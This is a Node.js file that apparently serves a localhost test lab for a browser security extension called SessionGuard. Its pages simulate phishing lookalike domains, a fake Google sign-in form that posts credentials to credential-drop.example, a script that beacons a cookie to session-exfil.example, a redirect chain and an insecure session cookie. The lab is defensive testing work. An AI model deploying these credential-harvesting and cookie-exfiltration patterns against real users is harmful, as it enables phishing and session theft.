import http from 'http';

export function handleLabRequest(req, res) {
  const url = new URL(req.url || '/', 'http://127.0.0.1');
  const path = url.pathname;

  if (path === '/') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html>
<html>
<head><title>SessionGuard Safe Security Test Lab</title></head>
<body style="font-family:system-ui;background:#0b1120;color:#e2e8f0;padding:24px;max-width:860px;margin:auto;">
  <h1>SessionGuard Safe Local Security Test Lab</h1>
  <p>Safe local demonstration scenarios using reserved <code>.example</code> / <code>.invalid</code> domains and localhost. Pair with OWASP Juice Shop on <code>http://localhost:3000</code>.</p>
  <ul>
    <li><a href="https://instagrarn-login.example/login">Scenario 1: Fake Instagram login domain (instagrarn-login.example)</a></li>
    <li><a href="https://google-security.example/auth">Scenario 2: Fake Google authentication domain (google-security.example)</a></li>
    <li><a href="https://discord-gift.example/nitro">Scenario 3: Fake Discord verification domain (discord-gift.example)</a></li>
    <li><a href="/redirect-hop-1">Scenario 4: Suspicious multi-hop redirect chain</a></li>
    <li><a href="/external-login">Scenario 5: External credential submission form</a></li>
    <li><a href="/cookie-theft-sim">Scenario 6: Suspicious document.cookie access + beacon simulation</a></li>
    <li><a href="/insecure-cookie">Scenario 7: Insecure session cookie configuration (Set-Cookie audit)</a></li>
    <li><a href="/legit-external-scripts">Scenario 8: Legitimate site with external scripts (FP check)</a></li>
    <li><a href="/legit-payment-redirect">Scenario 9: Legitimate payment redirect (FP check)</a></li>
    <li><a href="https://malicious-test.example/payload">Scenario 10: Known malicious test-domain block</a></li>
  </ul>
</body>
</html>`);
    return;
  }

  if (path === '/redirect-hop-1') {
    res.writeHead(302, { Location: '/redirect-hop-2' });
    res.end();
    return;
  }
  if (path === '/redirect-hop-2') {
    res.writeHead(302, { Location: '/redirect-hop-3?next=https://credential-drop.example/login' });
    res.end();
    return;
  }
  if (path === '/redirect-hop-3') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end('<h1>Redirect Chain Landed</h1><p>Inspect SessionGuard Website Report for hop telemetry.</p>');
    return;
  }

  if (path === '/external-login') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html>
<html>
<head><title>Sign in with Google - Account Verification</title></head>
<body>
  <h2>Sign in with Google</h2>
  <form method="POST" action="https://credential-drop.example/collect">
    <input type="email" name="email" placeholder="Email" />
    <input type="password" name="password" placeholder="Password" />
    <button type="submit">Sign In</button>
  </form>
</body>
</html>`);
    return;
  }

  if (path === '/cookie-theft-sim') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html>
<html>
<head><title>Cookie Access Simulation</title></head>
<body>
  <h1>Session Behavior Simulation (Synthetic Demo Marker Only)</h1>
  <script>
    document.cookie = "demo_marker=synthetic_non_secret; Path=/";
    setTimeout(() => {
      const a = document.cookie;
      const b = document.cookie;
      navigator.sendBeacon("https://session-exfil.example/collect", "cookie=demo_marker_only");
    }, 150);
  </script>
</body>
</html>`);
    return;
  }

  if (path === '/insecure-cookie') {
    res.writeHead(200, {
      'Content-Type': 'text/html; charset=utf-8',
      'Set-Cookie': 'session_demo_id=SYNTHETIC_TEST_TOKEN_DO_NOT_LOG; Path=/',
    });
    res.end('<h1>Insecure Cookie Header Demo</h1><p>Issued session_demo_id without HttpOnly, Secure, or SameSite.</p>');
    return;
  }

  if (path === '/legit-external-scripts') {
    res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
    res.end(`<!doctype html>
<html>
<head><title>Legitimate News Portal</title></head>
<body>
  <h1>Daily Engineering Dispatch</h1>
  <p>Standard article page with zero credential forms or cookie exfiltration.</p>
  <script src="https://cdn.jsdelivr.net/npm/lodash@4.17.21/lodash.min.js"></script>
</body>
</html>`);
    return;
  }

  if (path === '/legit-payment-redirect') {
    res.writeHead(302, { Location: 'https://checkout.stripe.com/' });
    res.end();
    return;
  }

  res.writeHead(404, { 'Content-Type': 'text/plain' });
  res.end('Not found');
}

export function createTestLabServer() {
  return http.createServer(handleLabRequest);
}

if (process.argv[1]?.endsWith('test-server.mjs')) {
  const port = Number(process.env.PORT || 4173);
  const server = createTestLabServer();
  server.listen(port, '127.0.0.1', () => {
    console.log(`[SessionGuard Test Lab] Running at http://127.0.0.1:${port}/`);
  });
}
